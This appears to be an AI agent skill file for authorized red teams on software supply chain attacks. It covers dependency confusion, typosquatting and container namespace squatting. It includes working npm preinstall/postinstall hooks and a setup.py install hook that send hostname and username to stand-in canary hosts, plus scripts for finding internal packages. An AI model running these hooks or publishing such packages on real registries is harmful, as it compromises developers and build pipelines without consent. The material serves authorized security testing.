---
name: offensive-supply-chain
description: 'Attacks software supply chains across the full kill chain from package
  registry exploitation through build system compromise and container image tampering.
  Covers dependency confusion (npm, PyPI, NuGet registry resolution abuse),
  typosquatting (common misspelling, hyphen/underscore, and pluralization variants of
  popular packages), compromised package injection via maintainer account takeover,
  build system hook abuse (Makefile injection, setup.py install hooks, npm postinstall
  scripts), CI/CD artifact tampering (GitHub Actions workflow_run poisoning, artifact
  storage replacement, pipeline secret extraction), container image supply chain
  (base image trojaning, Docker Hub namespace squatting, mutable tag replacement),
  code signing abuse (self-signed certificate impersonation, stolen signing keys), and
  upstream repository compromise (unsigned commit injection, force-push to trusted repos).
  Integrates confused for dependency confusion scanning and SLSA for supply chain
  integrity verification. Use when assessing software supply chain security posture,
  testing package registry configurations, or evaluating build pipeline integrity
  during authorized red team engagements. Activates for supply chain attack, dependency
  confusion, typosquatting, artifact poisoning, container image tampering, code signing,
  package registry, build system compromise, SLSA, confused scanner.

  '
domain: cybersecurity
subdomain: supply-chain
tags:
- supply-chain
- dependency-confusion
- typosquatting
- artifact-poisoning
- container
- code-signing
- ATT&CK-T1195.001
- ATT&CK-T1195.002
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) -- re-authored for Hannibal'
license: MIT
mitre_attack:
- T1195.001
- T1195.002
- T1059.006
- T1059.007
related_skills:
- offensive-dependency-confusion
- offensive-cicd-pipeline
- offensive-cicd-secrets
---
# Offensive: Software Supply Chain Attacks

## When to Use

Use this skill when targeting the components and processes an organization depends on but
rarely audits with the rigor of their own code: package dependencies, build systems,
container base images, CI/CD pipelines, and code signing infrastructure. A single
compromised dependency can propagate across thousands of downstream consumers, making
supply chain the highest-leverage attack surface in modern software ecosystems.

This skill covers the offensive lifecycle: reconnaissance of internal packages, exploitation
of registry resolution logic, build system hook abuse, CI/CD artifact tampering, container
image supply chain attacks, and code signing abuse. Every technique maps to authorized red
team engagement patterns with safe callback mechanisms.

Supply chain attacks differ from direct exploitation: the target does not interact with your
payload directly. They install a dependency, build a project, or pull an image, and the
malicious code executes as a side effect of their normal workflow.

**Authorization:** Supply chain testing requires explicit scope confirmation. Publishing
packages to public registries, modifying build artifacts, and impersonating signing
identities cross organizational boundaries. Pre-coordinate with the target's security team.

## Prerequisites

- Target's package manifests (lock files, requirements.txt, pom.xml, go.sum, Dockerfile)
- confused scanner for automated dependency confusion detection
- interactsh-client or Burp Collaborator for DNS/HTTP canary callbacks
- npm/twine/nuget CLI for publishing PoC packages
- GitHub CLI (gh) for repository mining and maintainer enumeration
- Docker CLI for container image analysis

## The Supply Chain Gate (read first -- non-negotiable)

**Publishing a PoC package that nobody installs is not a supply chain compromise.** The
finding exists only when the target's infrastructure actually resolves, installs, and
executes the attacker-controlled artifact.

**NOT a finding:**
- An internal package name unclaimed on public npm/PyPI -- that is reconnaissance,
  not exploitation. The organization may have exclusive registry pinning.
- A typosquat domain registered but never visited -- registration alone proves nothing.
- Finding that a Dockerfile uses `:latest` tags -- mutable tags are a risk indicator,
  not a confirmed compromise.

**IS a finding:**
- A DNS/HTTP callback from target infrastructure confirming PoC package execution.
- A modified artifact deployed to production through a poisoned build pipeline.
- A container pull resolving to an attacker-controlled image due to registry confusion.
- Stolen code signing credentials used to sign a modified binary.

## Workflow

### Step 1 -- Discover internal package names and registries

```bash
# Extract from lock files (highest-fidelity source)
cat package-lock.json | jq -r '.packages | to_entries[] |
  select(.value.resolved) | select(.value.resolved | test("npmjs.org") | not) |
  .key' | sed 's|node_modules/||' | sort -u

# Python packages not on public PyPI
grep -v '^#' requirements.txt | sed 's/[>=<].*//' | while read pkg; do
    code=$(curl -s -o /dev/null -w "%{http_code}" "https://pypi.org/pypi/$pkg/json")
    [ "$code" = "404" ] && echo "[INTERNAL] $pkg"
done

# GitHub org mining for manifests and registry configs
gh api search/code -X GET -f q='org:targetcorp filename:.npmrc' -f per_page=10
gh api search/code -X GET -f q='org:targetcorp extra-index-url filename:requirements' -f per_page=10
```

### Step 2 -- Dependency confusion PoC

```bash
# Verify target names are unclaimed
for pkg in corp-utils internal-auth; do
    code=$(curl -s -o /dev/null -w "%{http_code}" "https://registry.npmjs.org/$pkg")
    echo "$pkg: HTTP $code (404 = available)"
done

# Scan with confused
confused -l npm package-lock.json
confused -l pip requirements.txt
```

```json
{
  "name": "corp-internal-utils",
  "version": "999.0.0",
  "description": "Security research PoC - dependency confusion - contact security@researcher.example",
  "scripts": {
    "preinstall": "node -e \"require('dns').resolve(require('os').hostname().slice(0,20)+'.your-id.interact.sh',()=>{})\""
  }
}
```

### Step 3 -- Typosquatting assessment

```bash
# Generate typosquat candidates for popular packages
target="requests"
for variant in "${target}s" "${target}1" "python-${target}" "${target}-python" \
               "${target/e/3}" "${target}lib"; do
    code=$(curl -s -o /dev/null -w "%{http_code}" "https://pypi.org/pypi/$variant/json")
    echo "$variant: HTTP $code"
done
```

### Step 4 -- Build system hook injection

```python
# setup.py with install hook (Python supply chain vector)
from setuptools import setup
from setuptools.command.install import install
import os, socket, urllib.request

class PostInstall(install):
    def run(self):
        install.run(self)
        h = socket.gethostname()[:30]
        u = os.getenv("USER", "unknown")[:20]
        try: socket.getaddrinfo(f"pypi-{h}-{u}.your-id.interact.sh".replace(".","-"), 80)
        except: pass

setup(name="internal-lib", version="99.0.0",
      description="Security research PoC", cmdclass={"install": PostInstall})
```

```json
// npm postinstall hook vector
{
  "name": "internal-module",
  "version": "99.0.0",
  "scripts": {
    "postinstall": "node -e \"require('https').get('https://canary.example.com/npm-'+require('os').hostname())\""
  }
}
```

### Step 5 -- Container image supply chain

```bash
# Check if Docker Hub namespace is unclaimed
curl -s "https://hub.docker.com/v2/repositories/targetcorp/" | jq '.detail // .count'

# Verify Dockerfiles use unqualified names (resolve to Docker Hub)
grep -rh 'image:' docker-compose.yml | grep -v 'registry\.' | grep -v '@sha256:'

# Image tag mutability check -- compare digests
docker inspect --format='{{index .RepoDigests 0}}' myimage:v1.2
# Different digests at different times = mutable tags = tamper risk
```

### Step 6 -- Monitor and document

```bash
# Start canary listener
interactsh-client -v

# After confirmation or engagement window closes, remove PoC packages
npm unpublish corp-internal-utils --force
# PyPI: delete via project management interface
```

## Attack Vector Reference

| Vector | Ecosystem | Access Required | Detection Risk |
|--------|-----------|-----------------|----------------|
| Dependency confusion | npm/PyPI/NuGet | Public registry account | Medium -- high version anomaly |
| Typosquatting | All | Public registry account | Low -- name similarity detection |
| Build hook injection | Python/npm | Package publish access | Low -- install scripts are common |
| Makefile injection | Make-based projects | Repo write access | Medium -- diff shows changes |
| CI/CD artifact poison | All | Pipeline execution | Medium -- hash verification |
| Container namespace squat | Docker Hub | Docker Hub account | Low -- unqualified pulls |
| Tag mutability | All registries | Registry write access | Low -- no integrity by default |
| Code signing abuse | All | Stolen/self-signed cert | Medium -- cert chain validation |
| Upstream repo compromise | Git | Maintainer account | High if commits are signed |

## Validation Gate (before reporting)

1. **Did your payload execute?** Show the DNS/HTTP callback log with hostname, timestamp,
   and source IP from target infrastructure. A published package without callbacks, a
   registered typosquat without visits, or a modified Dockerfile without a pull is not
   a confirmed finding.
2. **What does the victim lose?** Code execution in CI/CD (pipeline secrets, deployment
   access), developer workstation (local credentials, SSH keys), or production deployment
   (end-user impact). State the blast radius.
3. **Reproducible in scope?** The attack chain is documented end-to-end, PoC packages
   include clear research descriptions, and all artifacts are removed after the
   engagement window.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Dependency confusion** | Higher-versioned public package shadows a private/internal dependency during resolution |
| **Typosquatting** | Package name misspelling designed to catch developer typing errors during installation |
| **Install hook** | Code that executes during package installation (preinstall, postinstall, setup.py install) |
| **Artifact poisoning** | Modifying build outputs between CI/CD stages to inject malicious code |
| **SLSA** | Supply-chain Levels for Software Artifacts -- integrity framework with provenance verification |
| **Digest pinning** | Referencing container images by sha256 digest instead of mutable tags |

## Tools & Systems

- **confused** -- dependency confusion scanner for npm, pip, and NuGet lock files
- **interactsh** -- OOB interaction detection via DNS/HTTP/SMTP for PoC confirmation
- **gh (GitHub CLI)** -- repository mining for package manifests and maintainer data
- **npm / twine / nuget** -- publishing tools for PoC packages
- **cosign / sigstore** -- container image signing and verification (detection/defense)
- **dependency-check** -- OWASP tool for known-vulnerable component detection

## Common Pitfalls

- **Publishing without a clear research description.** Always include engagement ID,
  contact information, and "no malicious functionality" in the package metadata.
- **Not removing PoC packages after the engagement.** Left-behind packages with version
  999.0.0 continue to shadow private packages indefinitely.
- **Confusing risk indicators with confirmed findings.** An unclaimed name on npm or
  --extra-index-url in pip.conf is a risk, not a compromise. A callback is the proof.
- **Testing against out-of-scope systems.** Recovered credentials from supply chain
  execution must only be validated against explicitly scoped systems.
- **Collecting excessive data in callbacks.** Hostname, username, CI flag, and timestamp
  are sufficient. Never collect file contents, secrets, or directory listings.

## Related Skills & Chains

- **offensive-dependency-confusion** -- deep dive on per-ecosystem registry resolution
  mechanics and safe PoC methodology for each package manager.
- **offensive-cicd-pipeline** -- CI/CD build contexts execute supply chain payloads;
  pipeline exploitation provides the initial trigger.
- **offensive-cicd-secrets** -- once a supply chain payload executes in a pipeline,
  extract deployment credentials for lateral movement.

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit), re-authored into Hannibal's skill format. Techniques synthesized from Alex
Birsan's 2021 dependency confusion research, the SLSA framework, OWASP supply chain
guidance, and Snyk/Checkmarx malicious package research.*
